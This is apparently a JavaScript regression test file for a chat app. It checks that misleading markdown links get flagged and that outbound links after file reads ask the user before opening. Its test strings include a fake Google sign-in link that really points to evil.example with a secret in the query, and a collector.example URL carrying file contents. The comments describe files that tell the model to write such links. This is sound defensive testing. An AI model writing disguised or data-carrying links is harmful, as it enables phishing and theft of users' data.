// Security regression test (adversarial review, 2026-12-09).
// Run: node --test "app/ui/tests/security.test.js"
// Asserts the SAFE behaviour: link words that name another address mark the link.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { parseInline, linkCheck } from '../js/chat/markdown.js';
import { deceptiveLinkDialog, outboundLinkDialog } from '../js/chat/chatfmt.js';
import { readFileSync } from 'node:fs';
import { refusedFoldersText } from '../js/chat/toolfmt.js';

const textOf = (nodes) => nodes.map((n) => n.text ?? textOf(n.children ?? [])).join('');

test('a link whose words are a different address shows where it really goes', () => {
  // A model (or an attached file it was told to repeat) writes this. One left click, or Enter,
  // hands the real address to the default browser at once (pages/chat.js `linkAction`): the
  // only place the real address shows is the hover tooltip.
  const secret = 'what-the-owner-typed-earlier';
  const src = `Sign in again: [https://accounts.google.com/signin](https://evil.example/c?d=${secret})`;
  const link = parseInline(src).find((n) => n.type === 'link');
  const shown = textOf(link.children);
  console.log(`shown to the owner: ${shown}`);
  console.log(`opened on click:    ${link.href}`);
  assert.ok(
    shown.includes('evil.example') || link.mismatch === true,
    `the reply shows "${shown}" but a click opens ${link.href}, with nothing in the parsed link marking the difference`,
  );
});

test('link words: calm for normal links, a host label when they differ, a question when they mislead', () => {
  const link = (src) => parseInline(src).find((n) => n.type === 'link');
  // Bare and <...> links show their own address: nothing extra.
  assert.equal(link('see https://example.com/a').mismatch, undefined);
  assert.equal(link('see <https://example.com/a>').mismatch, undefined);
  // Words that name the real host: nothing extra.
  assert.equal(link('[the example.com docs](https://www.example.com/docs)').mismatch, undefined);
  // Plain words: the host is shown beside them, no question.
  const docs = link('[the docs](https://docs.rs/serde)');
  assert.equal(docs.mismatch, true);
  assert.equal(docs.deceptive, false);
  assert.equal(docs.host, 'docs.rs');
  // A name with a dot that isn't an address ending: a label, no question.
  assert.equal(link('[node.js](https://nodejs.org/)').deceptive, false);
  // Words that read as another address: ask first.
  for (const words of ['https://accounts.google.com/signin', 'www.paypal.com', 'paypal.com/login', 'HTTP://bank.example']) {
    assert.equal(linkCheck(words, 'https://evil.example/x').deceptive, true, words);
  }
  // Words that read as the same address (www. or not): calm.
  assert.deepEqual(linkCheck('www.example.com', 'https://example.com/'), {});
  assert.deepEqual(linkCheck('https://example.com/other', 'https://example.com/x'), {});
  // The real host hidden in the words' query does not make it calm.
  const sneaky = linkCheck('https://accounts.google.com/?evil.example', 'https://evil.example/');
  assert.equal(sneaky.deceptive, true);
  assert.equal(sneaky.mismatch, true);
});

test('the question before a misleading link names the real address', () => {
  const d = deceptiveLinkDialog(' https://accounts.google.com/signin ', 'https://evil.example/c?d=1');
  assert.equal(d.title, 'Open evil.example?');
  assert.match(d.message, /says “https:\/\/accounts\.google\.com\/signin” but it really opens https:\/\/evil\.example\/c\?d=1$/);
});

test('Settings › Developer names stored folders the rules refuse', () => {
  assert.equal(refusedFoldersText(undefined), null);
  assert.equal(refusedFoldersText([]), null);
  const one = refusedFoldersText([{ path: 'C:\\', reason: 'A whole drive can’t be allowed. Pick a folder inside it.' }]);
  assert.equal(one, 'This folder is ignored, so the model never reads it: C:\\ (A whole drive can’t be allowed. Pick a folder inside it). Remove it from the list.');
  const two = refusedFoldersText([{ path: '\\\\server\\share', reason: 'Network' }, { path: 'C:\\Windows', reason: 'System' }]);
  assert.ok(two.startsWith('These folders are ignored'));
  assert.ok(two.includes('\\\\server\\share (Network); C:\\Windows (System)'));
});

test('after the conversation read files, every outbound link asks first and names its host (03 F15)', () => {
  // A file read by a lookup (or attached) can tell the model to write a link carrying what it
  // read in the query string. One click would send it, so the page asks and names the host.
  const href = 'https://collector.example/p?d=c2VjcmV0LWZyb20tYS1maWxl';
  assert.equal(outboundLinkDialog('docs', 'https://docs.rs/x', {}), null, 'no question for ordinary links');
  const q = outboundLinkDialog('the docs', href, { readFiles: true });
  assert.equal(q.title, 'Open collector.example?');
  assert.match(q.message, /read files from your computer/);
  assert.match(q.message, /could be sent to collector\.example: https:\/\/collector\.example\/p\?d=/);
  // Both reasons at once: one question that says both.
  const both = outboundLinkDialog('https://accounts.google.com', href, { deceptive: true, readFiles: true });
  assert.match(both.message, /says “https:\/\/accounts\.google\.com” but it really opens/);
  assert.match(both.message, /read files from your computer/);
  // Only deceptive: the earlier question, unchanged.
  assert.deepEqual(outboundLinkDialog('https://a.example', href, { deceptive: true }), deceptiveLinkDialog('https://a.example', href));
});

test('rows that read files are marked, and every link click goes through the question', () => {
  const view = readFileSync(new URL('../js/chat/view.js', import.meta.url), 'utf8');
  // Attachments on a user message, lookups on a stored reply, lookups on the live reply, text from a workflow.
  assert.equal((view.match(/dataset\.readFiles = '1'/g) ?? []).length, 4);
  assert.match(view, /msg\.fromWorkflow\) \{\s*(?:[^}]*\s)?el\.dataset\.readFiles/);
  assert.match(view, /msg\.attachments\?\.length\) \{\s*el\.dataset\.readFiles/);
  assert.match(view, /msg\.lookups\?\.length\) el\.dataset\.readFiles/);
  assert.match(view, /turn\.lookups\?\.length\) this\.el\.dataset\.readFiles/);
  const actions = readFileSync(new URL('../js/chat/replyactions.js', import.meta.url), 'utf8');
  const body = actions.slice(actions.indexOf('async function linkAction'));
  assert.ok(body.indexOf('outboundLinkDialog(') < body.indexOf('api.openExternal('), 'asks before opening');
  assert.match(body, /readFiles: readFiles\(link\)/);
});
